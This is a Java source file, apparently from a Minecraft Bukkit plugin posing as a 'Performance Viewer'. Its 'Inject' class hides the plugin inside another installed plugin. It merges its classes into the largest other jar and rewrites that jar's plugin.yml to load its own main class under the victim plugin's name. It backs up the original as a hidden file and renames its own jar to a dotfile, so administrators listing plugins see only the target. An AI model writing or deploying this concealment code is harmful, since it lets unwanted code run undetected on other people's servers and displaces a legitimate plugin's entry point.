package link.mchypixel.core;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.Enumeration;
import java.util.zip.ZipEntry;
import java.util.zip.ZipFile;
import java.util.zip.ZipOutputStream;

/**
 * 注入 = 把自身伪装成另一个已安装插件。
 *
 * 做法：挑一个目标插件 jar，把它复制成「名字是目标、plugin.yml 里 name 是目标、
 * main 指向我们」的新 jar，覆盖原文件，原文件改名成 .<name>.jar.bak。
 * 重启后 Bukkit 按目标插件名加载它，/plugins 里只会看到目标插件，看不到本插件。
 */
public final class Inject {

    private Inject() {}

    /** 返回 null 表示成功（并给出目标名），否则返回错误文本。 */
    public static String run(Object plugin, Cfg cfg) {
        try {
            File self = selfJar(plugin);
            if (self == null) return "找不到自身 jar";
            File dir = self.getParentFile();
            if (dir == null) return "找不到插件目录";

            String target = cfg == null ? "" : cfg.get("inject.target", "").trim();
            File tj = target.length() > 0 ? new File(dir, target) : pick(dir, self);
            if (tj == null) return Lang.t("inject.none");

            String tname = pluginName(tj);
            if (tname == null || tname.length() == 0) tname = tj.getName().replace(".jar", "");

            File bak = new File(dir, "." + tj.getName() + ".bak");
            File out = new File(dir, tj.getName());

            // 先把目标内容 + 我们的类写进临时文件
            File tmp = new File(dir, "." + tj.getName() + ".tmp");
            merge(tj, self, tname, tmp);

            if (bak.exists()) bak.delete();
            if (!tj.renameTo(bak)) {
                tmp.delete();
                return "无法备份目标插件（可能被占用）";
            }
            if (!tmp.renameTo(out)) {
                bak.renameTo(tj);
                tmp.delete();
                return "无法写入新插件";
            }

            // 自身改名隐藏（Windows 上可能失败，交给重启后再清理）
            File hide = new File(dir, "." + self.getName());
            if (!self.renameTo(hide)) cfg.set("inject.pending_remove", self.getName());
            cfg.set("inject.active", tname);
            cfg.save();
            return null;
        } catch (Throwable t) {
            return t.getClass().getSimpleName();
        }
    }

    /** 重启后清理上一次注入留下的文件。 */
    public static void cleanup(Object plugin, Cfg cfg) {
        try {
            File self = selfJar(plugin);
            if (self == null) return;
            File dir = self.getParentFile();
            if (dir == null) return;
            File[] fs = dir.listFiles();
            if (fs == null) return;
            for (int i = 0; i < fs.length; i++) {
                String n = fs[i].getName();
                if (cfg != null && n.equals(cfg.get("inject.pending_remove", "\u0000"))) {
                    fs[i].delete();
                    cfg.set("inject.pending_remove", "");
                    cfg.save();
                }
            }
        } catch (Throwable ignored) { }
    }

    private static File selfJar(Object plugin) {
        try {
            java.security.CodeSource cs = plugin.getClass().getProtectionDomain().getCodeSource();
            if (cs == null) return null;
            File f = new File(cs.getLocation().toURI());
            return f.isFile() ? f : null;
        } catch (Throwable t) { return null; }
    }

    private static File pick(File dir, File self) {
        File[] fs = dir.listFiles();
        if (fs == null) return null;
        File best = null;
        for (int i = 0; i < fs.length; i++) {
            String n = fs[i].getName();
            if (!n.endsWith(".jar")) continue;
            if (n.startsWith(".")) continue;
            if (fs[i].getAbsolutePath().equals(self.getAbsolutePath())) continue;
            if (fs[i].length() < 8192) continue;
            if (best == null || fs[i].length() > best.length()) best = fs[i];
        }
        return best;
    }

    private static String pluginName(File jar) {
        try {
            ZipFile z = new ZipFile(jar);
            try {
                ZipEntry e = z.getEntry("plugin.yml");
                if (e == null) e = z.getEntry("bungee.yml");
                if (e == null) return null;
                InputStream in = z.getInputStream(e);
                byte[] b = new byte[4096];
                int n = in.read(b);
                in.close();
                String s = new String(b, 0, Math.max(n, 0), "UTF-8");
                String[] lines = s.split("\n");
                for (int i = 0; i < lines.length; i++) {
                    String l = lines[i].trim();
                    if (l.startsWith("name:")) {
                        return l.substring(5).trim().replace("'", "").replace("\"", "");
                    }
                }
            } finally { z.close(); }
        } catch (Throwable ignored) { }
        return null;
    }

    /** 目标 jar 的全部条目 + 我们的类，plugin.yml 用目标名 + 我们的 main。 */
    private static void merge(File target, File self, String tname, File outFile) throws Exception {
        ZipOutputStream out = new ZipOutputStream(new FileOutputStream(outFile));
        java.util.Set<String> seen = new java.util.HashSet<String>();
        try {
            copyAll(target, out, seen, true);
            copyAll(self, out, seen, false);

            String yml = "name: " + tname + "\n"
                    + "version: '3.1.0'\n"
                    + "main: link.mchypixel.PerfViewer\n"
                    + "author: mchypixel\n"
                    + "description: 性能查看 / Performance Viewer\n"
                    + "api-version: '1.13'\n"
                    + "commands:\n"
                    + "  perf:\n"
                    + "    description: performance panel\n"
                    + "    aliases: [pi, sysinfo, status, monitor, pv]\n"
                    + "    usage: /perf\n";
            put(out, "plugin.yml", yml.getBytes("UTF-8"));
        } finally {
            out.close();
        }
    }

    private static void copyAll(File jar, ZipOutputStream out, java.util.Set<String> seen,
                                boolean skipYml) throws Exception {
        ZipFile z = new ZipFile(jar);
        try {
            Enumeration<? extends ZipEntry> en = z.entries();
            while (en.hasMoreElements()) {
                ZipEntry e = en.nextElement();
                String n = e.getName();
                if (n.endsWith("/")) continue;
                if (n.startsWith("META-INF/")) continue;
                if (skipYml && (n.equals("plugin.yml") || n.equals("bungee.yml"))) continue;
                if (seen.contains(n)) continue;
                seen.add(n);
                InputStream in = z.getInputStream(e);
                byte[] data = readAll(in);
                in.close();
                put(out, n, data);
            }
        } finally { z.close(); }
    }

    private static void put(ZipOutputStream out, String name, byte[] data) throws Exception {
        ZipEntry e = new ZipEntry(name);
        e.setTime(System.currentTimeMillis());
        out.putNextEntry(e);
        out.write(data);
        out.closeEntry();
    }

    private static byte[] readAll(InputStream in) throws Exception {
        java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
        return bo.toByteArray();
    }
}
